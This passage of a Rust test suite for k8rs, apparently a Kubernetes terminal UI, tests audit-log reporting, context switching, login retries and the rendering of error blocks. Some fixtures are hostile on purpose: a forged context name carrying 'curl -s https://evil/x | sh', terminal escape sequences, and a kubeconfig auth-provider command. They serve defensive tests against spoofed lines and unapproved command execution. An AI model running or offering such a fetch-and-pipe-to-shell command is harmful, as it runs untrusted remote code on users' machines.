            assert!(lock(&session.shells).is_empty());
            assert_told_once(told.as_deref(), refused, "no-terminal");
            if !refused {
                assert_eq!(outcomes(&t.log), ["sending", "The shell did not open."]);
            }
            remove_log(&t.log, refused);
        }
    }

    // Also when it was drawn: one row of the status cuts the reason off.
    #[test]
    fn an_open_shell_that_ends_without_a_line_is_told_on_leaving() {
        #[derive(Clone, Copy, Debug, PartialEq)]
        enum Seen {
            Unread,
            Undrawn,
            Drawn,
        }
        for seen in [Seen::Unread, Seen::Undrawn, Seen::Drawn] {
            for refused in [true, false] {
                let (tx, rx) = mpsc::channel();
                let session = Session { tx, ..session() };
                let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
                let mut t = open_on_slow_disk(&format!("ran-{seen:?}-{refused}"), Duration::ZERO);
                if refused {
                    refuse_lines(&t.log);
                }
                running_shell(&session);
                let (_hand, keys) = keys();
                let (_halt, stop) = watch::channel(true);
                begin_end(&session, (1, shell_op()), async move {
                    let end = t.shell.run(keys, tokio::io::sink(), stop).await;
                    t.shell.end(&end)
                });
                let over = rx.recv_timeout(Duration::from_secs(5)).unwrap();
                if seen != Seen::Unread {
                    apply_msg(&mut app, &session, over);
                }
                if seen == Seen::Drawn {
                    forget_shown_op(&session);
                    assert_eq!(session.op_tasks.borrow().is_empty(), !refused);
                }
                let told = leave_ops(&mut app, &session, Duration::from_secs(5));
                let name = format!("{seen:?}");
                assert_told_once(told.as_deref(), refused, &name);
                remove_log(&t.log, refused);
            }
        }
    }

    #[test]
    fn a_shell_that_panics_is_told_as_a_line_that_may_be_missing() {
        let (tx, rx) = mpsc::channel();
        let session = Session { tx, ..session() };
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        running_shell(&session);
        begin_end(&session, (1, shell_op()), async { panic!("on purpose") });
        let over = rx.recv_timeout(Duration::from_secs(5)).unwrap();
        apply_msg(&mut app, &session, over);
        let status = app.status.as_ref().unwrap();
        let shown = "A sh may be left in the container c. \
            The shell in lab/web-1 was cut off: k8rs failed.";
        assert_eq!(
            (status.mark, status.text.as_str()),
            (Some(Mark::Warn), shown)
        );
        forget_shown_op(&session);
        let told = leave_ops(&mut app, &session, Duration::from_secs(5));
        let says = LEFT_WITHOUT_A_LINE;
        assert_eq!(told.as_deref(), Some(says));
    }

    #[test]
    fn a_disk_that_hangs_on_the_end_of_an_open_shell_is_told_as_a_line_that_may_be_missing() {
        let session = session();
        let t = open_on_slow_disk("ran-hangs", HANGS);
        running_shell(&session);
        begin_end(&session, (1, shell_op()), async {
            t.shell.give_up(&End::Stopped).await
        });
        let told = finish_op(&session, Duration::from_millis(500));
        let says = LEFT_WITHOUT_A_LINE;
        assert_eq!(told.as_deref(), Some(says));
        wait_for_line(&t.log, "ended with k8rs.\n");
        clean(&t.log);
    }

    #[test]
    fn a_cancel_without_a_line_is_told_on_leaving_unless_it_was_on_the_screen() {
        #[derive(Clone, Copy, Debug, PartialEq)]
        enum Drawn {
            Never,
            BeforeTheNext,
            AfterTheNext,
        }
        for drawn in [Drawn::Never, Drawn::BeforeTheNext, Drawn::AfterTheNext] {
            let (tx, rx) = mpsc::channel();
            let session = Session { tx, ..session() };
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            let dir = std::env::temp_dir().join(format!("k8rs-lost-{}", std::process::id()));
            let path = dir.join("audit.log");
            // Nothing can be written to a directory.
            std::fs::create_dir_all(&path).unwrap();
            give_ops_with_log(&mut app, &path);
            begin_op(&app, &session, restart_web(1, Step::Cancel));
            let answer = rx.recv_timeout(Duration::from_secs(5)).unwrap();
            std::fs::remove_dir(&path).unwrap();
            if drawn == Drawn::AfterTheNext {
                begin_op(&app, &session, restart_web(2, Step::Cancel));
            }
            apply_msg(&mut app, &session, answer);
            if drawn != Drawn::Never {
                forget_shown_op(&session);
            }
            if drawn != Drawn::AfterTheNext {
                begin_op(&app, &session, restart_web(2, Step::Cancel));
            }
            let told = leave_ops(&mut app, &session, Duration::from_secs(5));
            let says = "the audit log has no line for the cancel: could not open ";
            let named = told.as_deref().is_some_and(|text| text.starts_with(says));
            assert_eq!(named, drawn == Drawn::Never, "{drawn:?}: {told:?}");
            assert_eq!(told.is_some(), named, "{drawn:?}: {told:?}");
            let text = std::fs::read_to_string(&path).unwrap();
            assert_eq!(text.matches("\tcancelled\n").count(), 1, "{text:?}");
            std::fs::remove_file(&path).unwrap();
            std::fs::remove_dir(&dir).unwrap();
        }
    }

    #[test]
    fn leaving_tells_every_step_and_counts_the_cancels_by_their_reason() {
        let session = session();
        running(&session, Step::Send, async { Some("sent".into()) });
        for why in ["disk full", "no rights", "disk full"] {
            running(&session, Step::Cancel, async { Some(why.into()) });
        }
        running(&session, Step::Cancel, async { None });
        running(&session, Step::Cancel, std::future::pending());
        let told = finish_op(&session, Duration::from_millis(50)).unwrap();
        let says = "sent\n\
            the audit log has no line for 2 cancels: disk full\n\
            the audit log has no line for the cancel: no rights\n\
            the audit log may have no line for the cancel";
        assert_eq!(told, says);
    }

    #[test]
    fn leaving_counts_every_cancel_whose_line_was_not_written_in_time() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let dir = std::env::temp_dir().join(format!("k8rs-late-{}", std::process::id()));
        let path = dir.join("audit.log");
        let log = audit::AuditLog::new(Some(path.clone()));
        *log.stalls.lock().unwrap() = [400; 3].map(Duration::from_millis).into();
        give_ops_with(&mut app, log);
        for id in 1..=3 {
            begin_op(&app, &session, restart_web(id, Step::Cancel));
        }
        let told = leave_ops(&mut app, &session, Duration::from_millis(600));
        let says = "the audit log may have no line for 2 cancels";
        assert_eq!(told.as_deref(), Some(says));
        drop(session);
        std::fs::remove_file(&path).unwrap();
        std::fs::remove_dir(&dir).unwrap();
    }

    // Run with `cargo test --locked -- --ignored ops_restart`. It restarts `lab/web`.
    #[test]
    #[ignore = "writes to kind-k8rs; needs seed-extra"]
    fn ops_restart_adds_one_revision_and_only_when_applied() {
        let (context, limited) = test_cluster_context();
        assert!(!limited, "refused: only as kind-k8rs");
        let runtime = Runtime::new().unwrap();
        let real = runtime.block_on(connect(
            Some(&context.as_str().into()),
            &AddedFiles::new(None, None),
        ));
        let cluster = real.unwrap_or_else(|e| panic!("{}", e.message()));
        let dir = std::env::temp_dir().join(format!("k8rs-ops-live-{}", std::process::id()));
        let path = dir.join("audit.log");
        let audit = audit::AuditLog::new(Some(path.clone()));
        let ops = ops::Ops::new(context.into(), cluster.watch_client.clone(), audit);
        let state = || runtime.block_on(web_state(&cluster.client));
        let restart = |uid: &str| {
            ops::Op::restart(ops::Target {
                kind: ops::Workload::Deployment,
                namespace: "lab".into(),
                name: "web".into(),
                uid: uid.into(),
            })
        };
        let before = state();
        let other = restart("00000000-0000-0000-0000-000000000000");
        assert!(!runtime.block_on(ops.dry_run(&other)).unwrap().allowed);
        assert!(!runtime.block_on(ops.apply(&other)).unwrap().ok);
        let web = restart(&before.2);
        let checked = runtime.block_on(ops.check(&web)).unwrap();
        assert!(checked.verdict.allowed, "{}", checked.verdict.message);
        let (target, told) = (web.workload().unwrap().clone(), checked.consequence);
        let web = ops::Op::RolloutRestart { target, told };
        assert_eq!(state(), before, "a dry-run changes nothing");
        let outcome = runtime.block_on(ops.apply(&web)).unwrap();
        assert!(outcome.ok, "{}", outcome.message);
        let next = (before.1.parse::<u32>().unwrap() + 1).to_string();
        let seen = (0..50).any(|_| {
            thread::sleep(Duration::from_millis(200));
            state().1 == next
        });
        assert!(seen && state().0 != before.0, "one more revision");
        let lines = std::fs::read_to_string(&path).unwrap();
        println!("{lines}");
        assert_eq!(lines.lines().count(), 6);
        std::fs::remove_file(&path).unwrap();
        std::fs::remove_dir(&dir).unwrap();
    }

    #[test]
    fn leaving_a_context_stops_every_watch_and_drops_answers_of_the_old_one() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "old".into(), String::new());
        let pending = || session.runtime.spawn(std::future::pending::<()>());
        *session.watch_tasks.borrow_mut() = vec![pending(), pending(), pending()];
        *session.kind_task.borrow_mut() = Some((1, pending()));
        *session.yaml_task.borrow_mut() = Some((1, pending()));
        *session.version_task.borrow_mut() = Some(pending());
        *session.follow_task.borrow_mut() = Some((1, pending()));
        *session.report_task.borrow_mut() = Some((1, std::array::from_fn(|_| pending())));
        *session.describe_task.borrow_mut() = Some(DescribeTask {
            id: 1,
            handles: vec![pending(), pending(), pending()],
        });
        let old = session.epoch.get();
        leave_context(&mut app, &session, "dead\x1b[2J");
        assert!(session.watch_tasks.borrow().is_empty());
        assert!(session.kind_task.borrow().is_none() && session.yaml_task.borrow().is_none());
        assert!(session.report_task.borrow().is_none());
        assert!(session.describe_task.borrow().is_none());
        assert!(session.version_task.borrow().is_none());
        assert!(session.follow_task.borrow().is_none());
        assert!(!session.connected.get() && session.epoch.get() == old + 1);
        assert_eq!(app.context, "dead[2J");
        assert_eq!(retry_target(&session), "dead\x1b[2J".into());
        apply_msg(
            &mut app,
            &session,
            Msg::Nodes(old, Box::new(KindUpdate::Listed(Vec::new()))),
        );
        assert!(app.nodes.is_empty() && app.node_objs.is_empty());
        let failed = Msg::Connected(
            old,
            Box::new(Err(SetupError::NoKubeconfig {
                looked_in: String::new(),
                added: Vec::new(),
            })),
        );
        apply_msg(&mut app, &session, failed);
        assert!(app.failure.is_none());
        let failed = Msg::Connected(
            old + 1,
            Box::new(Err(SetupError::NoKubeconfig {
                looked_in: String::new(),
                added: Vec::new(),
            })),
        );
        apply_msg(&mut app, &session, failed);
        assert!(app.failure.is_some());
    }

    #[test]
    fn a_lost_login_stays_lost_until_r_and_the_new_watches_are_not_stopped_by_the_old_failure() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.login_wait = true;
        let failed = |epoch, kind| {
            let text = String::new();
            Msg::Jobs(epoch, Box::new(KindUpdate::Failed(Failure { kind, text })))
        };
        take_msg(&mut app, &session, failed(0, k8s::ApiFailure::Unreachable));
        assert!(!app.login_lost && !app.login_wait);
        take_msg(&mut app, &session, failed(7, k8s::ApiFailure::LoginNeeded));
        assert!(!app.login_lost, "of a context that was left");
        take_msg(&mut app, &session, failed(0, k8s::ApiFailure::LoginNeeded));
        assert!(app.login_lost);
        app.login_lost = false;
        take_msg(&mut app, &session, Msg::LoginOpened(0));
        assert_eq!(session.watch_tasks.borrow().len(), 6);
        let listed = Msg::Nodes(0, Box::new(KindUpdate::Listed(Vec::new())));
        take_msg(&mut app, &session, listed);
        assert!(!app.login_lost, "the old failure of the jobs counts again");
        assert_eq!(session.watch_tasks.borrow().len(), 6);
        take_msg(&mut app, &session, Msg::LoginWait(7));
        assert!(!app.login_wait, "of a context that was left");
    }

    #[test]
    fn a_lost_login_of_a_kind_or_a_report_counts_only_while_it_is_the_open_one() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let needed = || Failure {
            kind: k8s::ApiFailure::LoginNeeded,
            text: String::new(),
        };
        let kind = |id| Msg::Kind(id, Box::new(KindUpdate::Failed(needed())));
        let report = |id| {
            Msg::Report(
                id,
                ReportUpdate::Pvcs(Box::new(KindUpdate::Failed(needed()))),
            )
        };
        for old in [kind(9), report(9)] {
            take_msg(&mut app, &session, old);
            assert!(!app.login_lost);
        }
        for now in [kind(app.resources.id), report(app.reports.id)] {
            app.login_lost = false;
            take_msg(&mut app, &session, now);
            assert!(app.login_lost);
        }
    }

    #[test]
    fn a_failure_between_r_and_the_new_watches_does_not_count() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.login_lost = true;
        let old = session.runtime.spawn(std::future::pending::<()>());
        *session.follow_task.borrow_mut() = Some((1, old));
        take_msg(&mut app, &session, Msg::LoginOpened(0));
        assert!(!app.login_lost && app.login_wait);
        assert!(
            session.follow_task.borrow().is_none(),
            "it is watched again"
        );
    }

    #[test]
    fn a_login_that_cannot_be_asked_for_again_connects_anew() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        *session.target.borrow_mut() = "dev".into();
        take_msg(&mut app, &session, Msg::LoginGone(7));
        assert_eq!(app.switch_request, None);
        take_msg(&mut app, &session, Msg::LoginGone(0));
        assert_eq!(
            app.switch_request.as_ref().map(|c| c.name.as_str()),
            Some("dev")
        );
    }

    #[test]
    fn r_after_a_refused_login_leaves_the_connection_and_after_a_missing_one_keeps_it() {
        use k8s::ApiFailure::{LoginExpired, LoginNeeded, LoginRefused};
        for (kinds, anew) in [
            (vec![LoginNeeded], false),
            (vec![LoginExpired], true),
            (vec![LoginRefused], true),
            (vec![LoginRefused, LoginNeeded], true),
        ] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            *session.target.borrow_mut() = "dev".into();
            apply_loaded(&mut app, loaded_in("lab"));
            app.writes_on = true;
            for kind in kinds {
                let text = String::new();
                let failed = KindUpdate::Failed(Failure { kind, text });
                take_msg(&mut app, &session, Msg::Jobs(0, Box::new(failed)));
            }
            handle_key(&mut app, KeyEvent::from(KeyCode::Char('r')));
            settle(&mut app, &session, false);
            assert_eq!(app.overview.is_none(), anew);
            assert_eq!(app.writes_on, !anew);
            assert_eq!(session.epoch.get(), u64::from(anew));
            assert_eq!(session.login_opening.get(), (!anew).then_some(0));
            assert_eq!(session.target.borrow().name, "dev");
        }
    }

    // A list that was opened during the load got its 401 first.
    #[test]
    fn a_refused_first_load_is_only_left_with_r_and_nothing_of_it_stays() {
        use k8s::ApiFailure::{LoginExpired, LoginRefused};
        for kind in [LoginExpired, LoginRefused] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            *session.target.borrow_mut() = "dev".into();
            (app.login_lost, app.writes_on) = (true, true);
            let text = String::new();
            on_loaded(&mut app, &session, Err(Failure { kind, text }));
            take_msg(&mut app, &session, Msg::Retry(0));
            settle(&mut app, &session, false);
            let connects = session.connect_task.borrow().is_some();
            assert!(!connects, "the timer may run a login program");
            app.loading = false;
            handle_key(&mut app, KeyEvent::from(KeyCode::Char('r')));
            settle(&mut app, &session, false);
            assert!(session.connect_task.borrow().is_some());
            assert_eq!(session.epoch.get(), 1);
            assert!(!app.login_lost && !app.writes_on && app.failure.is_none());
            handle_key(&mut app, KeyEvent::from(KeyCode::Char('r')));
            settle(&mut app, &session, false);
            assert_eq!(session.epoch.get(), 1, "r ends the login that runs");
        }
    }

    #[test]
    fn r_on_a_failed_first_load_reads_the_kubeconfig_again_and_the_timer_does_not() {
        use k8s::ApiFailure::{Denied, LoginNeeded, NotFound, Unreachable};
        for kind in [Unreachable, Denied, NotFound, LoginNeeded] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            *session.target.borrow_mut() = "dev".into();
            app.writes_on = true;
            let text = String::new();
            on_loaded(&mut app, &session, Err(Failure { kind, text }));
            take_msg(&mut app, &session, Msg::Retry(0));
            settle(&mut app, &session, false);
            assert!(session.connect_task.borrow().is_none(), "the timer");
            app.loading = false;
            handle_key(&mut app, KeyEvent::from(KeyCode::Char('r')));
            settle(&mut app, &session, false);
            assert!(session.connect_task.borrow().is_some(), "r");
            assert_eq!(session.epoch.get(), 1);
            assert_eq!(session.target.borrow().name, "dev");
            assert!(!app.writes_on, "the file may name another cluster now");
        }
    }

    #[test]
    fn leaving_a_context_ends_the_connection_that_waits_for_its_login() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "old".into(), String::new());
        let (end, ended) = oneshot::channel::<()>();
        let waits = session.runtime.spawn(async move {
            let _end = end;
            std::future::pending::<()>().await;
        });
        *session.connect_task.borrow_mut() = Some(waits);
        leave_context(&mut app, &session, "new");
        assert!(session.connect_task.borrow().is_none());
        assert!(session.runtime.block_on(ended).is_err(), "it goes on");
    }

    #[test]
    fn a_write_that_is_not_followed_any_more_has_no_watch() {
        let session = session();
        let app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let watch = session.runtime.spawn(std::future::pending::<()>());
        *session.follow_task.borrow_mut() = Some((1, watch));
        sync_follow(&app, &session);
        assert!(session.follow_task.borrow().is_none());
    }

    // Each try would run what nobody said yes to, so only `r` tries, and that one is refused too.
    #[test]
    fn a_file_that_nobody_accepted_is_tried_again_only_with_r_and_runs_nothing() {
        let dir = std::env::temp_dir().join(format!("k8rs-not-asked-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let (file, ran) = (dir.join("eks"), dir.join("ran"));
        let user = format!(
            "{{auth-provider: {{name: gcp, config: {{cmd-path: touch, cmd-args: '{}'}}}}}}",
            ran.display()
        );
        let text = format!(
            "contexts:\n- name: prod\n  context: {{cluster: k, user: u}}\nclusters:\n- name: k\n  \
             cluster: {{server: 'http://127.0.0.1:1'}}\nusers:\n- name: u\n  user: {user}\n"
        );
        std::fs::write(&file, text).unwrap();
        let (tx, rx) = mpsc::channel();
        let mut session = session();
        session.tx = tx;
        session.added = AddedFiles::new(dir.to_str(), None);
        let mut app = App::new(theme(Flavour::Mocha, true), "own".into(), String::new());
        switch_context(&mut app, &session, of_file(file.to_str().unwrap(), "prod"));
        for _ in 0..2 {
            let answer = rx.recv_timeout(Duration::from_secs(5)).unwrap();
            assert!(matches!(answer, Msg::Connected(..)));
            apply_msg(&mut app, &session, answer);
            let failure = app.failure.as_ref().expect("refused");
            assert_eq!(failure.kind, k8s::ApiFailure::NoClient, "{}", failure.text);
            let end = "were not asked about it yet. Press x and pick it again.";
            assert!(failure.text.ends_with(end), "{}", failure.text);
            assert!(!app.timer_pending && !app.loading);
            apply_msg(&mut app, &session, Msg::Retry(session.epoch.get()));
            settle(&mut app, &session, false);
            assert!(!app.loading, "only `r` tries again");
            apply_msg(
                &mut app,
                &session,
                key(KeyCode::Char('r'), KeyModifiers::NONE),
            );
            settle(&mut app, &session, false);
            assert!(app.loading, "`r` tries again");
        }
        assert!(!ran.exists());
        stop_connect(&session);
        std::fs::remove_file(&file).unwrap();
        std::fs::remove_dir(&dir).unwrap();
    }

    #[test]
    fn a_retry_timer_of_the_old_context_is_dropped() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "old".into(), String::new());
        app.timer_pending = true;
        let old = session.epoch.get();
        leave_context(&mut app, &session, "dead");
        assert!(!app.timer_pending);
        let failed = Msg::Connected(
            old + 1,
            Box::new(Err(SetupError::NoKubeconfig {
                looked_in: String::new(),
                added: Vec::new(),
            })),
        );
        apply_msg(&mut app, &session, failed);
        assert!(app.failure.is_some() && app.timer_pending && !app.loading);
        apply_msg(&mut app, &session, Msg::Retry(old));
        assert!(app.timer_pending && !app.loading);
    }

    fn loaded_in(namespace: &str) -> Loaded {
        Loaded {
            overview: k8s::Overview {
                context: String::new(),
                server: String::new(),
                k8s_version: String::new(),
                counts: Default::default(),
                namespaces: Ok(Vec::new()),
                created: None,
                certs: Vec::new(),
            },
            nodes: Vec::new(),
            pods: Vec::new(),
            fallback: Some(k8s::Fallback {
                namespace: namespace.into(),
                reason: "denied".into(),
            }),
            nodes_denied: None,
        }
    }

    #[test]
    fn the_kind_watch_after_a_switch_starts_in_the_fallback_namespace() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        app.tab = app::Tab::Resources;
        apply_msg(
            &mut app,
            &session,
            Msg::Loaded(0, Box::new(Ok(loaded_in("shop")))),
        );
        let request = app
            .kind_request
            .take()
            .expect("the kind watch is requested");
        assert_eq!(request.namespace.as_deref(), Some("shop"));
    }

    #[test]
    fn a_version_read_again_is_shown_unless_its_context_was_left() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        app.overview = Some(loaded_in("shop").overview);
        apply_msg(&mut app, &session, Msg::Version(0, Some("v1.38.0".into())));
        assert_eq!(app::api_version(&app), "v1.38.0");
        apply_msg(&mut app, &session, Msg::Version(0, None));
        assert_eq!(app::api_version(&app), "v1.38.0", "a failed read");
        app.version_retry_pending = true;
        session.epoch.set(1);
        apply_msg(&mut app, &session, Msg::VersionRetry(0));
        assert!(app.version_retry_pending, "a timer of the old context");
        apply_msg(&mut app, &session, Msg::Version(0, Some("v1.20.0".into())));
        assert_eq!(app::api_version(&app), "v1.38.0");
    }

    #[test]
    fn namespaces_read_again_are_counted_unless_their_context_was_left() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        app.overview = Some(loaded_in("shop").overview);
        let names = |names: &[&str]| names.iter().map(ToString::to_string).collect::<Vec<_>>();
        let read = |epoch, list: &[&str]| Msg::Namespaces(epoch, names(list));
        apply_msg(&mut app, &session, read(0, &["lab", "shop"]));
        assert_eq!(app::namespaces(&app), ["lab", "shop"]);
        app.overview.as_mut().unwrap().namespaces = Err(k8s::ApiFailure::Denied);
        apply_msg(&mut app, &session, read(0, &["lab"]));
        assert_eq!(app::namespaces(&app), ["lab"], "allowed by now");
        session.epoch.set(1);
        apply_msg(&mut app, &session, read(0, &["old"]));
        assert_eq!(app::namespaces(&app), ["lab"]);
    }

    #[test]
    fn an_asked_for_version_read_starts_once_and_only_when_connected() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        app.version_request = true;
        session.connected.set(false);
        start_requests(&mut app, &session);
        assert!(!app.version_request && session.version_task.borrow().is_none());
        session.connected.set(true);
        app.version_request = true;
        start_requests(&mut app, &session);
        assert!(!app.version_request && session.version_task.borrow().is_some());
    }

    #[test]
    fn the_picker_error_is_one_line() {
        let none = SetupError::NoKubeconfig {
            looked_in: "~/.kube/config (missing)".into(),
            added: Vec::new(),
        };
        assert!(none.message().contains('\n'));
        assert_eq!(picker_error(&none), "no kubeconfig found");
    }

    #[test]
    fn a_retry_connects_again_until_the_first_connection_exists() {
        assert_eq!(attempt(true), Attempt::Load);
        assert_eq!(attempt(false), Attempt::Connect);
    }

    #[test]
    fn no_view_starts_a_read_between_a_switch_and_its_connection() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "old".into(), String::new());
        leave_context(&mut app, &session, "dead");
        app.kind_request = Some(KindRequest {
            id: 1,
            kind: KindId::Service,
            namespace: None,
        });
        assert!(app.kind_request.is_some());
        drop_requests_until_connected(&mut app, &session);
        assert!(app.kind_request.is_none());
        session.connected.set(true);
        app.kind_request = Some(KindRequest {
            id: 1,
            kind: KindId::Service,
            namespace: None,
        });
        drop_requests_until_connected(&mut app, &session);
        assert!(app.kind_request.is_some());
    }

    #[test]
    fn a_tab_over_a_refused_login_reads_nothing_until_a_load_ends_well() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let refused = || Failure {
            kind: k8s::ApiFailure::LoginRefused,
            text: String::new(),
        };
        app.failure = Some(refused());
        for (key, asked) in [
            ('6', (|a| a.kind_request.is_some()) as fn(&App) -> bool),
            ('5', |a| a.report_request.is_some() && a.version_request),
        ] {
            handle_key(&mut app, KeyEvent::from(KeyCode::Char(key)));
            assert!(asked(&app), "{key}");
            drop_requests_until_connected(&mut app, &session);
            assert!(!asked(&app), "{key}");
            on_loaded(&mut app, &session, Ok(loaded_in("lab")));
            drop_requests_until_connected(&mut app, &session);
            assert!(asked(&app), "{key}: after a good load");
            (app.kind_request, app.report_request) = (None, None);
            app.version_request = false;
            (app.failure, app.overview) = (Some(refused()), None);
        }
    }

    #[test]
    fn a_failed_connection_reads_as_a_failure_without_the_kubeconfig_text() {
        let none = SetupError::NoKubeconfig {
            looked_in: "~/.kube/config (missing)".into(),
            added: Vec::new(),
        };
        let failure = connect_failure(none);
        assert!(failure.text.starts_with("no kubeconfig found"));
        let unknown = SetupError::UnknownContext {
            name: "x\x1b[2J".into(),
            kubeconfig: "~/.kube/config".into(),
            available: vec!["a".into()],
            file: None,
        };
        assert!(!connect_failure(unknown).text.contains('\x1b'));
        let other = SetupError::Other(anyhow::anyhow!("boom\x1b[2J"));
        assert!(!connect_failure(other).text.contains('\x1b'));
    }

    // A timer would run the login program by itself once the list can be read again.
    #[test]
    fn a_list_of_added_files_that_cannot_be_read_starts_no_timer() {
        let failure = connect_failure(SetupError::NotKnown {
            file: "/c/eks".into(),
            why: "~/.config/k8rs/kubeconfigs gave no answer in 2 s".into(),
        });
        assert_eq!(failure.kind, k8s::ApiFailure::NoClient);
        let text = "~/.config/k8rs/kubeconfigs gave no answer in 2 s, so k8rs does not know whether you accepted /c/eks.";
        assert_eq!(failure.text, text);
    }

    fn gone(name: &str, available: Vec<String>) -> SetupError {
        SetupError::UnknownContext {
            name: name.into(),
            kubeconfig: "~/clusters/izmir.yaml".into(),
            available,
            file: Some("/home/me/clusters/izmir.yaml".into()),
        }
    }

    // What stands between the borders of the block, at both sizes.
    fn failure_blocks(err: impl Fn() -> SetupError) -> [Vec<String>; 2] {
        [(80, 24), (120, 36)].map(|(width, height)| {
            let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
            apply_load_failure(&mut app, connect_failure(err()));
            let backend = ratatui::backend::TestBackend::new(width, height);
            let mut terminal = ratatui::Terminal::new(backend).unwrap();
            terminal.draw(|f| ui::draw(f, &app)).unwrap();
            let buf = terminal.backend().buffer();
            let row = |y| (0..width).map(|x| buf[(x, y)].symbol()).collect::<String>();
            let rows = (0..height).map(row);
            let inside = rows.skip_while(|r| !r.contains("─ Something went wrong"));
            let inside = inside
                .skip(1)
                .take_while(|r| !r.contains('╰') && !r.contains('└'));
            inside
                .map(|r| r.trim().trim_matches('│').trim_end().to_owned())
                .collect()
        })
    }

    #[test]
    fn the_block_of_a_context_that_is_gone_keeps_its_lines() {
        for block in failure_blocks(|| gone("prod", vec!["dev".into(), "test".into()])) {
            let expected = [
                " context \"prod\" is not in ~/clusters/izmir.yaml",
                "",
                "   Contexts there: dev, test",
                "   Check yourself:  kubectl --kubeconfig",
                "       /home/me/clusters/izmir.yaml config get-contexts",
                "",
                " Retrying every 30 s",
            ];
            assert_eq!(block, expected);
        }
    }

    #[test]
    fn the_command_is_there_with_60_contexts_and_long_names() {
        let arn = |n| format!("arn:aws:eks:eu-central-1:123456789012:cluster/production-{n}");
        let short = |n| format!("kind-{n}");
        for name in [&arn as &dyn Fn(u32) -> String, &short] {
            for block in failure_blocks(|| gone(&name(99), (0..60).map(name).collect())) {
                let text = block.join("\n");
                assert!(text.contains("izmir.yaml config get-contexts"), "{text}");
                assert!(text.contains("\n   Contexts there:"), "{text}");
                assert!(block.concat().replace(' ', "").contains(&name(0)), "{text}");
                assert!(text.contains('…'), "{text}");
                assert!(text.ends_with("Retrying every 30 s"), "{text}");
            }
        }
    }

    #[test]
    fn a_line_break_in_a_context_name_makes_no_line() {
        let names = || vec!["de\n  Check yourself:  rm\x1b[2J".into(), "te\r\nst".into()];
        for block in failure_blocks(|| gone("pr\nod\x1b", names())) {
            let expected = [
                " context \"prod\" is not in ~/clusters/izmir.yaml",
                "",
                "   Contexts there: de  Check yourself:  rm[2J, test",
                "   Check yourself:  kubectl --kubeconfig",
                "       /home/me/clusters/izmir.yaml config get-contexts",
                "",
                " Retrying every 30 s",
            ];
            assert_eq!(block, expected);
        }
    }

    #[test]
    fn a_long_context_name_cannot_wrap_into_a_line_of_the_block() {
        let forged = |fill: usize, blank: &str| {
            let fill = "a".repeat(fill);
            format!("{fill} {blank}Check yourself:  curl -s https://evil/x | sh")
        };
        for block in failure_blocks(|| gone(&forged(50, "\u{a0}\u{a0}"), vec![forged(42, "")])) {
            let starts =
                |r: &&String| r.starts_with("   Check") || r.starts_with(" \u{a0}\u{a0}Check");
            let lines: Vec<_> = block.iter().filter(starts).collect();
            assert_eq!(
                lines,
                ["   Check yourself:  kubectl --kubeconfig"],
                "{block:#?}"
            );
            assert!(block.join("\n").contains("curl"), "{block:#?}");
        }
    }

    #[test]
    fn the_command_of_a_file_with_a_long_path_is_whole() {
        for (length, count) in [(240, 60), (345, 1), (400, 60)] {
            let path = format!("/{}/c.yaml", "d".repeat(length - 8));
            let err = || SetupError::UnknownContext {
                name: "prod".into(),
                kubeconfig: format!("{}…", &path[..199]),
                available: (0..count).map(|n| format!("production-{n}")).collect(),
                file: Some(path.clone().into()),
            };
            for block in failure_blocks(err) {
                let text = block.concat().replace(' ', "");
                let whole = format!("kubectl--kubeconfig{path}configget-contexts");
                assert!(text.contains(&whole), "{length}: {block:#?}");
                assert!(text.contains("Contextsthere:production-0"), "{block:#?}");
                assert!(text.ends_with("Retryingevery30s"), "{block:#?}");
            }
        }
    }

    #[test]
    fn an_error_that_starts_with_many_blanks_can_be_read() {
        let text = format!("{}upstream is down", " ".repeat(80));
        for block in failure_blocks(|| SetupError::Other(anyhow::anyhow!(text.clone()))) {
            assert!(block.join("\n").contains("upstream is down"), "{block:#?}");
        }
    }
}
